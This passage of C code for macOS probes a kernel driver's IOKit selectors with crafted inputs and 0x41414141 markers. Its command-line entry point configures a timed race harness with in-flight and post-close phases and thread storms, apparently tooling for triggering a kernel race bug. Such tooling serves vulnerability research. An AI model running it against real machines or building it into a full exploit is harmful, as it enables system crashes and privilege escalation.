        if (kr != KERN_SUCCESS) {
            rlog("probe: wake-port setup rc=0x%x", kr);
            IOServiceClose(conn);
            return -1;
        }

        surface = rh_make_surface();

        if (surface)
            surface_id = IOSurfaceGetID(surface);

        rlog("probe: surface id=0x%x", surface_id);

        /* sel16: one scalar input, one scalar output. */
        {
            uint64_t input[1];
            uint64_t output[1];
            uint32_t output_count;
            kern_return_t result;

            input[0] = surface_id;
            output[0] = 0;
            output_count = 1;

            result = IOConnectCallMethod(
                conn,
                16,
                input,
                1,
                NULL,
                0,
                output,
                &output_count,
                NULL,
                NULL
            );

            if (result == KERN_SUCCESS &&
                output_count >= 1) {
                event_key = output[0];
            }

            rlog(
                "probe sel=16 scal1in+scal1out "
                "rc=0x%x key=0x%llx",
                result,
                (unsigned long long)event_key
            );
        }

        /* sel13: 40-byte structure output only. */
        {
            uint8_t output_buffer[40];
            size_t output_size;
            kern_return_t result;

            memset(output_buffer, 0, sizeof(output_buffer));
            output_size = sizeof(output_buffer);

            result = IOConnectCallMethod(
                conn,
                13,
                NULL,
                0,
                NULL,
                0,
                NULL,
                NULL,
                output_buffer,
                &output_size
            );

            rlog(
                "probe sel=13 struct40out rc=0x%x size=%zu",
                result,
                output_size
            );
        }

        /* sel14 and sel15: two scalar inputs, no outputs. */
        {
            uint64_t input[2];
            kern_return_t result;

            input[0] = surface_id;
            input[1] = 0;

            result = IOConnectCallMethod(
                conn,
                14,
                input,
                2,
                NULL,
                0,
                NULL,
                NULL,
                NULL,
                NULL
            );

            rlog(
                "probe sel=14 scalars2 rc=0x%x",
                result
            );

            result = IOConnectCallMethod(
                conn,
                15,
                input,
                2,
                NULL,
                0,
                NULL,
                NULL,
                NULL,
                NULL
            );

            rlog(
                "probe sel=15 scalars2 rc=0x%x",
                result
            );
        }

        /* sel17: async reference + struct24, no outputs. */
        {
            uint64_t references[1];
            uint64_t input24[3];
            uint64_t bad_output[2];
            uint32_t bad_output_count;

            kern_return_t result;
            kern_return_t control_result;

            references[0] = 0x41414141ull;

            input24[0] = 0;
            input24[1] = event_key;
            input24[2] = 0x41414141ull;

            result = IOConnectCallAsyncMethod(
                conn,
                17,
                wake,
                references,
                1,
                NULL,
                0,
                input24,
                sizeof(input24),
                NULL,
                NULL,
                NULL,
                NULL
            );

            rlog(
                "probe sel=17 async struct24 rc=0x%x%s",
                result,
                result == KERN_SUCCESS
                    ? " <- INSERT RETURNED SUCCESS"
                    : ""
            );

            /* Negative control: forbidden scalar outputs. */
            bad_output[0] = 0;
            bad_output[1] = 0;
            bad_output_count = 2;

            control_result = IOConnectCallAsyncMethod(
                conn,
                17,
                wake,
                references,
                1,
                NULL,
                0,
                input24,
                sizeof(input24),
                bad_output,
                &bad_output_count,
                NULL,
                NULL
            );

            rlog(
                "probe sel=17 +2 scalar outputs "
                "control rc=0x%x expected=0xe00002c2",
                control_result
            );
        }

        /* sel18: struct24 input, no async reference or outputs. */
        {
            uint64_t input24[3];
            kern_return_t result;

            input24[0] = 0;
            input24[1] = event_key;
            input24[2] = 0;

            result = IOConnectCallMethod(
                conn,
                18,
                NULL,
                0,
                input24,
                sizeof(input24),
                NULL,
                NULL,
                NULL,
                NULL
            );

            rlog(
                "probe sel=18 struct24 remove rc=0x%x",
                result
            );
        }

        /* sel19: variable-size NUL-terminated input. */
        {
            uint8_t input[8];
            kern_return_t result;

            memset(input, 0, sizeof(input));
            memcpy(input, "probe", 5);

            result = IOConnectCallMethod(
                conn,
                19,
                NULL,
                0,
                input,
                sizeof(input),
                NULL,
                NULL,
                NULL,
                NULL
            );

            rlog(
                "probe sel=19 varsize string rc=0x%x",
                result
            );
        }

        IOServiceClose(conn);

        mach_port_mod_refs(
            mach_task_self(),
            wake,
            MACH_PORT_RIGHT_SEND,
            -1
        );

        mach_port_mod_refs(
            mach_task_self(),
            wake,
            MACH_PORT_RIGHT_RECEIVE,
            -1
        );

        if (surface)
            CFRelease(surface);
    }
#endif

    rlog("=== PROBE done ===");

    return 0;
}

/* ---------------------------------------------------------------------- */
/* CLI entry point                                                        */
/* ---------------------------------------------------------------------- */

#ifndef RH_NO_MAIN

int main(int argc, char **argv)
{
    rh_cfg_t cfg;
    const char *directory;
    int do_probe;
    int do_reset;
    int i;
    int rc;

    directory = ".";
    do_probe = 0;
    do_reset = 0;

    memset(&cfg, 0, sizeof(cfg));

    cfg.phase = RH_PHASE_BOTH;
    cfg.iters = 100;
    cfg.delay_min_us = 0;
    cfg.delay_max_us = 500;
    cfg.delay_step_us = 25;
    cfg.storm_threads = 1;
    cfg.storm_ms = 200;
    cfg.hold_ms = 50;

    for (i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--iters") &&
            i + 1 < argc) {
            cfg.iters =
                strtoull(argv[++i], NULL, 10);
        } else if (
            !strcmp(argv[i], "--delay-min") &&
            i + 1 < argc
        ) {
            cfg.delay_min_us =
                strtoull(argv[++i], NULL, 10);
        } else if (
            !strcmp(argv[i], "--delay-max") &&
            i + 1 < argc
        ) {
            cfg.delay_max_us =
                strtoull(argv[++i], NULL, 10);
        } else if (
            !strcmp(argv[i], "--delay-step") &&
            i + 1 < argc
        ) {
            cfg.delay_step_us =
                strtoull(argv[++i], NULL, 10);
        } else if (
            !strcmp(argv[i], "--phase") &&
            i + 1 < argc
        ) {
            const char *phase = argv[++i];

            if (!strcmp(phase, "inflight"))
                cfg.phase = RH_PHASE_INFLIGHT;
            else if (!strcmp(phase, "postclose"))
                cfg.phase = RH_PHASE_POSTCLOSE;
            else
                cfg.phase = RH_PHASE_BOTH;
        } else if (
            !strcmp(argv[i], "--hold-ms") &&
            i + 1 < argc
        ) {
            cfg.hold_ms = atoi(argv[++i]);
        } else if (
            !strcmp(argv[i], "--storm") &&
            i + 1 < argc
        ) {
            cfg.storm_threads =
                atoi(argv[++i]);
        } else if (
            !strcmp(argv[i], "--storm-ms") &&
            i + 1 < argc
        ) {
            cfg.storm_ms =
                atoi(argv[++i]);
        } else if (!strcmp(argv[i], "--probe")) {
            do_probe = 1;
        } else if (!strcmp(argv[i], "--reset")) {
            do_reset = 1;
        } else if (
            !strcmp(argv[i], "--dir") &&
            i + 1 < argc
        ) {
            directory = argv[++i];
        } else {
            fprintf(
                stderr,
                "usage: %s [--iters N] "
                "[--phase inflight|postclose|both] "
                "[--delay-min US] "
                "[--delay-max US] "
                "[--delay-step US] "
                "[--hold-ms MS] "
                "[--storm N] "
                "[--storm-ms MS] "
                "[--probe] [--reset] "
                "[--dir PATH]\n",
                argv[0]
            );
            return 2;
        }
    }

    if (rh_init(directory) != 0) {
        fprintf(
            stderr,
            "rh_init failed for %s\n",
            directory
        );
        return 1;
    }

    if (do_reset) {
        rh_reset_state();
        rh_deinit();
        return 0;
    }

    rc = do_probe
        ? rh_probe_selectors()
        : rh_run(&cfg);

    rh_deinit();

    return rc;
}

#endif /* RH_NO_MAIN */
